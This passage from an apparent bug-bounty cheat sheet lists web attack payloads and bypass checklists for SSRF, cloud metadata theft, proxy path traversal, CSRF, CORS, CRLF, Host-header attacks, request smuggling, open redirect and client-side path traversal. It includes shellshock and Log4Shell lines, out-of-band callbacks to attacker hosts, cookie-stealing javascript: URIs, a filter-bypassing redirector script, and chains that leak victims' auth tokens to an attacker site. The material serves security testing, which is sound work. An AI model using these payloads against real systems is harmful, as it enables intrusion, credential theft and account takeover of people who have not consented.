0x7f000001        = 127.0.0.1   (hex)     0x7f.0x00.0x00.0x01
0:0:0:0:0:FFFF:7F00:0001  /  [0:0:0:0:0:ffff:127.0.0.1]   # IPv4-mapped IPv6
127.000000000000.1                          # added zeros
127。0。0。1   /   127%E3%80%820%E3%80%820%E3%80%821   # ideographic-dot bypass
①②⑦.⓪.⓪.⓪                                  # enclosed-alphanumeric unicode
```
**WAF bypass (IPv6 + unicode)**: `http://[::ⓕⓕⓕⓕ:①⑥⑨。②⑤④。⑯⑨。②⑤④]:80` for metadata.

### DNS tricks (resolve to internal)
```
localtest.me / 127.0.0.1.nip.io / spoofed.burpcollaborator.net → 127.0.0.1
bugbounty.dod.network → 127.0.0.2     mail.ebc.apple.com → 127.0.0.6
1ynrnhl.xip.io → 169.254.169.254
customer1.app.localhost.my.company.127.0.0.1.nip.io → 127.0.0.1
```

### Domain/authority confusion (reach attacker while looking internal)
```
{domain}@attacker.com        attacker.com#{domain}       attacker.com\{domain}/
{domain}.attacker.com        attacker.com?{domain}       attacker.com%23@{domain}
attacker.com/{domain}        attacker.com%00{domain}     {domain}%6D@attacker.com
1.1.1.1 &@2.2.2.2# @3.3.3.3/                              # multi-IP / userinfo abuse
127.1.1.1:80\@127.2.2.2:80/  127.1.1.1:80#\@127.2.2.2:80/
next={domain}&next=attacker.com                          # parameter pollution
# Unicode slash trick:
https://www.victim.com(⁄)some(⁄)path(⁄)(ʔ)some=param(＃)hash@attacker.com
```
**Open-redirect chain**: point SSRF at attacker server that 302-redirects to internal IP/gopher (filter often not re-applied on redirect).

### Cloud metadata endpoints
```
# AWS (IMDSv1)
http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE]
http://169.254.169.254/latest/meta-data/   /user-data   /public-keys/0/openssh-key
# GCP (needs header: Metadata-Flavor: Google  OR  X-Google-Metadata-Request: True)
http://metadata.google.internal/computeMetadata/v1/   (?recursive=true)
http://metadata.google.internal/computeMetadata/v1beta1/   # beta needs NO header
# Azure (header: Metadata: true)
http://169.254.169.254/metadata/instance?api-version=2017-04-02
# DigitalOcean http://169.254.169.254/metadata/v1.json
# Oracle http://192.0.0.192/latest/   Alibaba http://100.100.100.200/latest/meta-data/
# OpenStack/Packet/HP Helion http://169.254.169.254/...
```

### Protocol smuggling
```
file:///etc/passwd
dict://<user>;<auth>@<host>:<port>/d:<word>:<database>:<n>
dict://attacker:11111/   sftp://evil.com:11111/   tftp://evil.com:12346/TESTUDPPACKET
ldap://localhost:11211/%0astats%0aquit
gopher://...   # use Gopherus for redis/memcached/FastCGI/SMTP; remote-method-guesser for Java RMI
```
### file:// bypasses
```
file:/etc/passwd?/        file:/etc/passwd%3F/       file:/etc%252Fpasswd/
file:///etc/?/../passwd   file:///etc/%3F/../passwd  file:///etc/passwd?/../passwd
file:${br}/et${u}c/pas${te}swd?/   file:$(br)/et$(u)c%252Fpas$(te)swd%3F/
```
### Other vectors
- SSRF via `Referer` header; via TLS SNI (`openssl s_client -connect target:443 -servername internal.host`).
- Command injection in fetched URL: `url=http://x.burpcollaborator.net?\`whoami\``.
- PDF renderers execute injected JS server-side (dynamic-PDF SSRF/XSS).
- Blind-SSRF→DoS: many sessions each downloading heavy files.
- Build a callback listener (PHP→Discord webhook) to catch blind hits.

---

## Attacking Secondary Context (reverse proxies / backends)

When a path segment is proxied to an internal backend, inject in that segment to reach hidden routes.

### Detect hidden reverse proxy
- `502` (RFC2616) or `483` (SIP) status codes; `Via`/`X-Via` headers; TRACE body contains `X-Forwarded-For`.
- Hop differences between `Server`/`Content-Type`/`Via`/HTML title/`address` tag. Tool: HTTP-Traceroute.py.

### Identify routing / fuzz the proxied segment
- Compare `/Endpoint-To-Proxy/../` vs `/` for body/header deltas.
- Encode payloads single/double/triple URL-encoded. Key chars: `. %2e`, `# %23`, `? %3F`, `& %26`, `/ %2F`, `@ %40`.
- Append after path: `..%2f%23`, `..;/`, `..%00/`, `..%0d/`, `..%5c`, `..\`, `..%ff/`, `%2e%2e%2f`, `.%2e/`.
- `OPTIONS` to enumerate methods; append `.json` to leak data.
- `PUT /Endpoint-To-Proxy` → `201 Created` often means writable/RCE.

### h2c / WebSocket smuggling
- `python3 h2csmuggler.py --scan-list url.txt --threads 5` (HTTP/2 cleartext).
- WebSocket smuggler: send upgrade req then a second internal req on same socket (see Sec-WebSocket-Version trick).

### Path-traversal by proxy stack (reach backend LFI/blacklist bypass)
```
# Nginx→Weblogic
GET /Endpoint-To-Proxy/#/../../../../../etc/passwd
# generic
GET /../../../../etc/passwd;/../Endpoint-To-Proxy
GET /Endpoint-To-Proxy../../../../../etc/passwd
GET /Endpoint-To-Proxy/..\..\..\..\..\etc\passwd
# Apache reverse proxy
GET /Endpoint-To-Proxy/..//../../../../etc/passwd
GET /Endpoint-To-Proxy/.git%3FAllowed              # %3F to bypass blacklist
# Nginx→Apache backend
GET /Endpoint-To-Proxy/../../../../../etc/passwd//../
# Nginx ..;/ (blacklist/CORS bypass)
GET /Endpoint-To-Proxy/..;/../../../../etc/passwd
# Pulse Secure SSL VPN routing
GET /Endpoint-To-Proxy/dana-na/../dana/html5acc/guacamole/../../../../etc/hosts?/dana/html5acc/guacamole/#
```

### Header-injection attacks via proxy
- **Host header injection / SSRF**: `Host: <collab>`, ambiguated `Host: company.com@<collab>`, space-prefixed dup Host, override request-line `GET https://company.com/... HTTP/1.1` + evil Host.
- **IP spoof / cache poison headers**: `X-Forwarded-For`, `X-Forwarded-Host`, `X-Client-IP`, `X-Originating-IP`, `True-Client-IP`, `X-Host`, `X-Forwarded-Scheme`, `X-Forwarded-Server` (single + doubled). XFF tricks: `0000::1`, `0177.1`.
- **Linkerd metadata**: `l5d-dtab: /$/inet/169.254.169.254/80` → AWS metadata.
- **Cache poisoning / DoS headers**: oversized headers, `X-Metachar-Header: \n`, `X-HTTP-Method-Override: PUT`, `X-Forwarded-Port`, `X-Forwarded-SSL: off`, `Max-Forwards: 0`, hop-by-hop abuse `Connection: close, Cookie`, `?param=cache` / oversized param values.
- **Content-Length with no body** → leaks internal info; **double `Content-Type`** / `Content-Type: */*` parser confusion.

### Injections through the proxied value
- **XSS**: `Referer: "><script src=//me.xss.ht></script>`; payload after endpoint; blind XSS in XFF/User-Agent.
- **RCE in User-Agent (shellshock)**: `User-Agent: () { :;}; echo $(</etc/passwd)`.
- **SSTI**: `/Endpoint-To-Proxy/(${T(java.lang.Runtime).getRuntime().exec('nslookup x.collab')})`.
- **SQLi**: `/Endpoint-To-Proxy/'xor(if(mid(database(),1,1)=0x41,sleep(30),0))or`.
- **CRLF**: body value `value%0A%01%09Host:%20x.collab`.
- **RCE via method/body**: change to `POST` with `<?php phpinfo(); ?>`; Struts `Content-Type: %{#context[...].addHeader(...)}`.
- **Parameter as path→SSRF/LFI/RCE**: JSON value `";@x.collab"`, `"../../../../etc/passwd"`, `"${nslookup x.collab}"`, `"&nslookup me.com&..."`, `xp_cmdshell` SQLi, blind-XSS gadget.
- **JSON→XML XXE**: switch `Content-Type: application/xml` and send DOCTYPE/entity or `xml-stylesheet`+remote DTD+XInclude+XSD combo.

---

## Bypass URL Filtration

(Localhost/IP/decimal/octal/hex/unicode forms — same set as the SSRF Localhost section above; recollapse the full enclosed-alphanumeric charset for fuzzing.)

### Domain parser confusion
```
https:attacker.com   https:/attacker.com   http:/\/\attacker.com   //attacker.com
\/\/attacker.com/   /\/attacker.com/   /attacker.com   %0D%0A/attacker.com
#attacker.com   @attacker.com   http://169.254.1698.254\@attacker.com
attacker%00.com   attacker%E3%80%82com   attacker。com   ⒶⓉⓉⒶⒸⓀⒺⓡ.Ⓒⓞⓜ
```
### Domain confusion (target vs attacker)
```
https://{domain}@attacker.com          https://attacker.com#{domain}
https://{domain}.attacker.com          https://attacker.com@{domain}
https://{domain}%6D@attacker.com       https://attacker.com%23@{domain}
https://attacker.com%00{domain}        https://attacker.com%0A{domain}
https://attacker.com%25%32%33@{domain} https://attacker.com\{domain}/
https://attacker.com;https://{domain}  https://attacker.com\@@{domain}
https://attacker.com://{domain}        //attacker.com:%252525252f@{domain}
/%09/attacker.com   attacker.com%09{domain}   attacker.com @{domain}
https://attacker.com\udfff@{domain}    https://attacker.com?.{domain}
https://evil.com/test@example.com
https://www.victim.com(⁄)some(⁄)path(⁄)(ʔ)some=param(＃)hash@attacker.com
androideeplink://attacker.com\@{domain}    androideeplink://a@{domain}:@attacker.com
next={domain}&next=attacker.com         # parameter pollution
```
### Path/extension bypass
```
https://metadata/vulnerable/path#/expected/path
https://metadata/vulnerable/path#.extension
https://metadata/expected/path/..%2f..%2f/vulnerable/path
../../../etc/passwd%00.png
```
### Tooling & tricks
- **recollapse** (BSidesLisbon/NahamCon 2022) — automated regex/normalization fuzzing; normalization table at 0xacb.com/normalization_table.
- **Redirect bypass** — host a 302 redirector so filter validates the harmless outer URL but backend follows to internal:
  ```python
  # python3 redirector.py 8000 http://127.0.0.1/
  class Redirect(BaseHTTPRequestHandler):
      def do_GET(self):
          self.send_response(302); self.send_header('Location', sys.argv[2]); self.end_headers()
  ```
- **Backslash-trick** — WHATWG treats `\` ≡ `/` (RFC3986 does not); exploits hostname/path boundary disagreement between validator and fetcher.

---

## DNS Rebinding (TOCTOU SSRF protection bypass)

Defeats IP-allowlist SSRF filters: validator resolves hostname→public IP (passes), then fetcher re-resolves (short TTL)→`127.0.0.1`/internal. Also bypasses browser same-origin via short-TTL flip to internal IP.

### Workflow
- Use **rbndr** (`lock.cmpxchg8b.com/rebinder.html`): host `<hexIP_A>.<hexIP_B>.rbndr.us` flips between the two IPs on each lookup. `7f000001` = 127.0.0.1.
  ```sh
  nslookup 7f000001.d83ad3ce.rbndr.us   # alternates 216.58.211.206 ↔ 127.0.0.1
  ```
- Send the SSRF request repeatedly until the fetch lands on the internal resolution.
- Tools: PayloadsAllTheThings DNS-Rebinding, nccgroup **singularity**.

### Real-lab chain (lessons)
- `Content-Type` swap (`application/x-www-form-urlencoded` → `application/json`) flipped a `403 invalid URL` into `403 requests to localhost not allowed` — confirmed the fetcher was actually reaching localhost.
- **API version downgrade** `v3`→`v2` exposed a less-protected SSRF param.
- Brute-forced internal dirs through the SSRF (`{"file_url":"http://7f000001.d83ad3ce.rbndr.us//api"}`) → enumerated `/users /status /employees`.
- **Parameter-name fix mattered**: `user_uuid` was ignored; correct internal param was `uuid` → reading another user's secret file. Always fuzz internal param names, not just the public ones.

---

# Request-Level Attacks

## CSRF — Cross-Site Request Forgery

Forces an authenticated victim to execute unwanted state-changing actions on an app where they are logged in.

### Defenses you'll meet (and must defeat)
1. CSRF tokens (server-generated, validated on state-changing requests)
2. SameSite cookies
3. JSON-only `Content-Type` enforcement
4. Re-authentication / password confirm on sensitive actions
5. Double-submit cookie (token in cookie + body must match)
6. Origin / Referer header validation
7. CAPTCHA
8. Custom application headers (e.g. `X-Requested-With`)

### Bypass techniques (checklist)
- [ ] **Clickjacking** the vulnerable form when no token exists
- [ ] **Change POST→GET** (or vice versa) — token may only be enforced on one method
- [ ] **Remove the CSRF token parameter entirely** — server may skip validation when absent
- [ ] **Leave the token empty** (`token=`)
- [ ] **Token reuse / weak integrity** — use another user's token, or a previously-issued token (not bound to session)
- [ ] **Double-submit bypass** — set both cookie and body to the same attacker-chosen invalid value
- [ ] **Strip Referer** with `<meta name="referrer" content="no-referrer">` to defeat Referer checks
- [ ] **JSON CSRF** — send body as `text/plain`, `application/x-www-form-urlencoded`, or `multipart/form-data` to forge a JSON request without preflight; pad to valid JSON
- [ ] **XSS → token theft** (read token from DOM, then forge request)
- [ ] **Subdomain takeover + CORS** to read the token
- [ ] **Token structure analysis** — split static vs dynamic components; static portion may be forgeable
- [ ] **User-Agent swap** (mobile vs desktop) — mobile flow may not enforce token

### Where to test
Auth actions, profile/email/password changes, account deletion, payments/transactions, security-settings changes, privilege escalation, logout (login-CSRF), password reset, any form submission.

---

## CORS — Cross-Origin Resource Sharing Misconfig

Browser mechanism for controlled cross-domain access; misconfig (reflected Origin + `Access-Control-Allow-Credentials: true`) leaks authenticated data.

### Origin payloads to try (reflection = vulnerable)
```
Origin: null
Origin: attacker.com
Origin: attacker.target.com
Origin: attackertarget.com
Origin: sub.attackertarget.com
```
- Switch method (GET↔POST)
- Subdomain variations using special characters
- IP-address bypass attempts with various separators
- Key tell: response echoes your `Origin` into `Access-Control-Allow-Origin` **and** sets `Access-Control-Allow-Credentials: true`

### Workflow — single target
1. Crawl/proxy target through Burp
2. Search responses for `Access-Control-*` headers
3. Inject `Origin:` with payloads above
4. If origin reflects in response → vulnerable

### Workflow — many targets
```bash
subfinder -d target.com -o domains.txt
cat domains.txt | httpx | tee -a alive.txt
# route alive hosts through Burp, repeat single-target test
```

### Tooling
```bash
cat http_https.txt | ./CorsMe -t 70    # CorsMe scanner
```
Impacts seen in the wild: account takeover, private info disclosure, XSS-chain.

---

## CRLF Injection

Injection of carriage return (`\r`, `%0D`, ASCII 13) + line feed (`\n`, `%0A`, ASCII 10) to terminate/forge HTTP header lines. Leads to **log poisoning** and **HTTP response splitting**.

### Cookie injection
```
http://www.example.net/%0D%0ASet-Cookie:mycookie=myvalue
```

### Disable XSS protection via injected header
```
%0D%0AX-XSS-Protection:0
```

### HTML / response-splitting injection
Inject CRLF then craft fake headers + full HTML body (e.g. manipulate `Content-Length`, then inject `<script>alert(1)</script>`) so the browser renders attacker content / phishing.

### Filter bypass — UTF-8 overlong / multibyte variants
```
%E5%98%8A   → %0A  (LF)
%E5%98%8D   → %0D  (CR)
```

---

## Host Header Injection / Attacks

### Checklist
- [ ] **Web cache poisoning via ambiguous requests**
- [ ] **Password reset poisoning**
  - [ ] Add **two `Host:` headers** in the request
  - [ ] Try `Host: localhost`
  - [ ] On AEM instances hitting `/api.json`, try cache poisoning via `Host:`, `X-Forwarded-Server:`, `X-Forwarded-Host:` — or `https://localhost/api.json HTTP/1.1`
  - [ ] `Host: redacted.com.evil.com`
  - [ ] `Host: evil.com/redacted.com`
  - [ ] `Host: example.com?.mavenlink.com`
  - [ ] `Host: javascript:alert(1);` (may trigger debug-mode XSS)
  - [ ] Host header → SQLi
  - [ ] Bypass front-server restrictions to reach forbidden files/dirs
  - [ ] Add **line wrapping** (indented/folded header)
  - [ ] Supply an **absolute URL** in the request line
- [ ] Web cache poisoning via Host header
- [ ] Exploit classic server-side vulns through Host
- [ ] **Bypass authentication / access restricted functionality**
- [ ] **Virtual-host brute-forcing** (reach internal sites)
- [ ] **Routing-based SSRF**
- [ ] **Connection-state attacks**

Spoofable injection headers: `X-Forwarded-Host`, `X-Forwarded-Server`, `X-Host`, duplicate `Host`.

---

## HTTP Request Smuggling

Front-end and back-end disagree on where one request ends (Content-Length vs Transfer-Encoding parsing) → bypass security controls, unauthorized data access, compromise other users.

### Discovery & exploitation
- **Find it:** timing-based payloads in Burp Repeater to confirm desync (slow response on follow-up = positive).
- **Exploit it:** chain with session-ID theft or XSS via reflected headers (e.g. capture next victim's request, or inject via `User-Agent`).
- Any endpoint can be vulnerable; **sensitive endpoints = highest impact** targets.

### Tools
- `smuggler.py` (defparam) — CLI, supports GET/POST
- **HTTP Request Smuggler** Burp extension (BApp store)

Classic classes: CL.TE, TE.CL, TE.TE, H2.CL, H2.TE (HTTP/2 downgrade).

---

## Open Redirect

User-controlled input redirects the browser to an attacker domain. POST-only open redirect = limited impact (no direct phishing).

### Allow-list / filter bypass payloads
```
https://allow_domain.hahwul.com
https://allow_domain@hahwul.com
https://www.hahwul.com#allow_domain
https://www.hahwul.com?allow_domain
https://www.hahwul.com\\allow_domain
https://www.hahwul.com&allow_domain
http:///////////www.hahwul.com
http:\\\\www.hahwul.com
http:\\/\\/www.hahwul.com
# if target accepts only google.com
https://google.com/amp/s/poc.attacker.com
```

### Open Redirect → XSS (javascript: URI payloads)
```
javascript:alert(1)
java%00script:        java%0Ascript:        java&tab;script:
java%0Ascript:al%0Aert()
java%0d%0ascript%0d%0a:alert(0)
javascript://%250Aalert(1)
javascript://%250Aalert(1)//?1
javascript://%250A1?alert(1):0
%09Jav%09ascript:alert(document.domain)
javascript://%250Alert(document.location=document.cookie)
/%09/javascript:alert(1)        //%5cjavascript:alert(1)
/%5cjavascript:alert(1)         javascript://%0aalert(1)
<>javascript:alert(1);          //javascript:alert(1)
/javascript:alert(1)
\\j\\av\\a\\s\\cr\\i\\pt\\:\\a\\l\\ert\\(1\\)
javascripT://anything%0D%0A%0D%0Awindow.alert(document.cookie)
javascript:confirm(1)           javascript:prompt(1)
javascript://https://whitelisted.com/?z=%0Aalert(1)
jaVAscript://whitelisted.com//%0d%0aalert(1);//
javascript://whitelisted.com?%a0alert%281%29
/x:1/:///%01javascript:alert(document.cookie)/
";alert(0);//
%26%2302java%26%23115cript:alert(document.domain)
javascript%3avar{a%3aonerror}%3d{a%3aalert}%3bthrow%2520document.domain
javascript:%61lert(1)
javascript:&#37&#54&#49lert(1)
javascript:%26%2337%26%2354%26%2349lert(1)
```

### Open Redirect → SSRF
PortSwigger lab: `stockApi` can't hit other hosts directly, but `path` param lands in `Location` of a redirect → chain it:
```
/product/nextProduct?path=http://192.168.0.12:8080/admin
/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

### Localhost / SSRF target encodings
```
http://127.0.0.1:80   http://127.1:80   http://127.000000000000000.1
http://0   http:@0/   http://0.0.0.0:80   http://[::]:80/   http://[::]:25/
http://[0:0:0:0:0:ffff:127.0.0.1]/thefile   http://①②⑦.⓪.⓪.⓪
# CIDR/dot bypass
http://127.127.127.127   127。0。0。1   127%E3%80%820%E3%80%820%E3%80%821
# Decimal           # Octal                       # Hex
http://2130706433/   http://0177.0000.0000.0001    http://0x7f000001/
http://3232235521/   http://017700000001           http://0xc0a80014/
http://3232235777/                                 0x7f.0x00.0x00.0x01
# DNS-to-localhost / metadata
localtest.me=127.0.0.1   127.0.0.1.nip.io   spoofed.burpcollaborator.net=127.0.0.1
bugbounty.dod.network=127.0.0.2   1ynrnhl.xip.io==169.254.169.254
```

### DOM-based open redirect
Vulnerable: `returnUrl = /url=(https?:\/\/.+)/.exec(location); location.href = returnUrl[1]`
Exploit: `https://target.com/post?postId=4&url=https://exploit-server.net/`

### Open Redirect via SVG upload
```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<svg onload="window.location='http://www.google.com'" xmlns="http://www.w3.org/2000/svg"></svg>
```

### Common injection parameters (fuzz these)
```
next url target rurl dest destination redir redirect_uri redirect_url redirect
view go return returnTo return_to checkout_url continue return_path
success data qurl login logout ext clickurl goto rit_url forward_url forward
pic callback_url jump jump_url originUrl origin Url desturl u page action
action_url sp_url service recurl uri link src linkAddress location burl
request backurl RedirectUrl ReturnUrl image_url
/redirect/{p}  /out/{p}  /cgi-bin/redirect.cgi?{p}  @attacker.com
```
Tool: `Oralyzer` (github.com/0xNanda/Oralyzer).

---

## X-Correlation / Correlation-Header Injection

Headers like `X-Request-ID`, `X-Correlation-ID` track requests but flow unvalidated into file systems, CI pipelines, logging, backend services → path traversal, header injection, OS command injection, Log4Shell, JSON injection. **Reflection in the response = strong indicator.** False positives: regex (UUID) validation or endpoint restriction.

### Methodology
1. **Identify** — inspect response headers + `access-control-*` for `-id`/`id` headers; grep proxy history; test reflection with `X-Request-ID: test123`.
2. **Fuzz** — error-based: inject `' " % & > [ $`, watch for 500s/odd behavior. Blind/OOB: blind XSS, OOB RCE, SQLi-DNS, Log4Shell → monitor Collaborator. Minimize special chars, use `$IFS` for spaces, add unique IDs.
3. **Confirm** via OOB logs, behavior changes, file access.

### Payloads
```
# Path traversal / file write
x-request-id: ../../../../var/www/html/<?phpinfo()?>.php
# Header injection
x-request-id: 1%0d%0ax-account:456
# Java header injection (overlong CR/LF)
x-request-id: 1%c4%8d%c4%8anew-header: f00
# OS command injection
x-request-id: $(id)
# Log4Shell
x-request-id: ${jndi:rmi://x${sys:java.version}.yourdomain/a}
# JSON injection
x-request-id: 1"}. "payload":{"account":"456","foo":"
```

### JSON-injection focus (often blind)
- Determine context: test `"` vs `\"`; probe premature endings (`1"}x}}` vs `1"}}}x`).
- Duplicate properties: `1", "foo":{"foo":"` + `"}, "id": "4567`
- Scenarios: S3 policy manipulation; JWT property injection (add `scope`/`user`).
- End payloads with `"`, `\"`, or `\` for detection.
- Build wordlists from API docs, traffic, Wayback; preserve casing.
- Unicode converter: r12a.github.io/app-conversion/

---

## Cross-Site / Client-Side Path Traversal (CSPT)

User-controlled input manipulates client-side-constructed file paths / resource URLs (JS builds the fetch URL from `?param`, hash, or path segment without sanitization). Primary modern impact: **CSPT2CSRF** — reroute an authenticated API request (with its auth/CSRF header) to a different endpoint.

### Anatomy
- **Source** (CSPT trigger): user-controlled data — DOM/reflected/stored, URL fragment, URL query, path params, DB-injected data. Triggers on page load or user action.
- **Sink** (exploitable endpoint): source value reflected into the **path** of another request; you control only the PATH (not host/headers/body, which inherit the legit request's restrictions).
- **Exploitable sink** = reachable endpoint sharing the same host, headers, body restrictions.
- Find sinks via: API docs, source-code review, Semgrep rules, Burp Bambda filters.

### CSPT2CSRF — Rocket.Chat (1-click)
Vulnerable client code:
```javascript
const appId = useSearchParameter('id');
const endpointAddress = appId ? `/apps/${appId}` : '/apps';
const downloadApp = useEndpoint('POST', endpointAddress);
```
Exploit URL (victim clicks "Install"):
```
/marketplace/private/install?id=../../../api/v1/users.logoutOtherClients&url=https://google.com
```
Targetable sinks: `/api/v1/livechat/department/:id/(un)archive`, `/api/v1/users.logoutOtherClients`, `/api/v1/users.2fa.enableEmail`, `/api/v1/dns.resolve.txt?url=...`.
Sink restrictions: POST, no mandatory body params beyond `url`/`downloadOnly`, attacker controls path + extra GET params, backend lax on extra body params.

### CSPT2CSRF — 1-click cancel bank card
Normal: invite link → `POST /invite/123456789/check` with `X-Xsrf-Token`. Traverse the `inviteCode`:
```
https://example.com/signup/invite?email=foo%40bar.com&inviteCode=123456789/../../../cards/123e4567-e89b-42d3-a456-556642440000/cancel?a=
```
→ becomes `POST /cards/<uuid>/cancel?a=/check` carrying the victim's CSRF token (body unchanged). A super-admin endpoint accepted the same pattern → privilege escalation.

### CSPT → external CSS injection (Acronis)
`makeCssLink()` builds `theme.{color_scheme}.css` from unsanitized param:
```
https://mc-beta-cloud.acronis.com/mc/?color_scheme=%2F..%2F..%2FPARAMETER
→ loads https://mc-beta-cloud.acronis.com/PARAMETER.css   (confirms CSPT)
```
Chained with open redirect in OIDC `state` param to load attacker CSS for data exfil:
```
color_scheme=/../../../api/2/idp/authorize/?client_id=<ID>&redirect_uri=%2Fhci%2Fcallback&response_type=code&scope=openid&state=http://localhost/css/core.css&nonce=...
```

### CSPT → 1-click CSRF in GitLab (rogue Sentry server)
Attacker configures error-tracking with a malicious Sentry URL returning error IDs with traversal:
```
../../../../api/v4/users/4?admin=true#
```
GitLab renders "ignore"/"resolve" buttons → click fires `PUT` to the injected API path. Impacts: privilege escalation (`PUT /users/:id`), group membership change (`PUT /groups/:id/members/:user_id/state`), approve member (`.../approve`). Blank error titles hide detail links to push the victim onto the action buttons.

### CSPT + blind SSRF = steal AUTH token
SSRF endpoint forwards the auth header to a `url` param but CSRF can't set auth headers directly. Use CSPT to reroute a legit authenticated request into the SSRF sink:
```
https://victimsite/users?id=/../../example?url=https://attacker-site/?payload
```
→ victim's browser sends the Authorization bearer to the attacker.

### WAF bypass via encoding + CSPT
WAF blocks negative-depth `../`. WAF and app decode differently → double-encode:
```
%252e%252e%2f   (browser/app sees ../, WAF doesn't)
https://example.com/viewpost/..%2f..%2f..%2fredirect%3fu=https:%2f%2fattacker.com
```
Chain CSPT + open redirect past WAF → XSS / session hijack.

### Sink exploitation takeaways
1. Pass parameters through the URL to manipulate backend behavior.
2. Use `?` to **append** extra query params.
3. Use `?`, `#`, `;` to **truncate/remove** trailing path/query (drop the legit suffix).
4. Backends often accept lax extra body params.
5. Some backends accept JSON body params as query params.
6. HTTP method override via `X-HTTP-Method-Override`.
7. URL-encode / double-encode to exploit path parsing.
8. Don't ignore non-POST sinks: PUT, PATCH, DELETE, GET all exploitable.

### Burp extension workflow (doyensec CSPTBurpExtension)
1. Crawl target to fill proxy history
2. Define scope → **Scan**
3. **Export Sources With Canary** → open all URLs in browser
4. Check passive-scanner issues
- Limitations: misses DOM/stored sources without canary token, client-side routing not captured, needs full crawl. Mitigate with source-code review + SAST (Semgrep custom rules).

### Tools / labs
- doyensec CSPTBurpExtension, CSPTPlayground; Eval Villain; DOMLoggerpp (kevin-mizu); Burp DOM Invader.
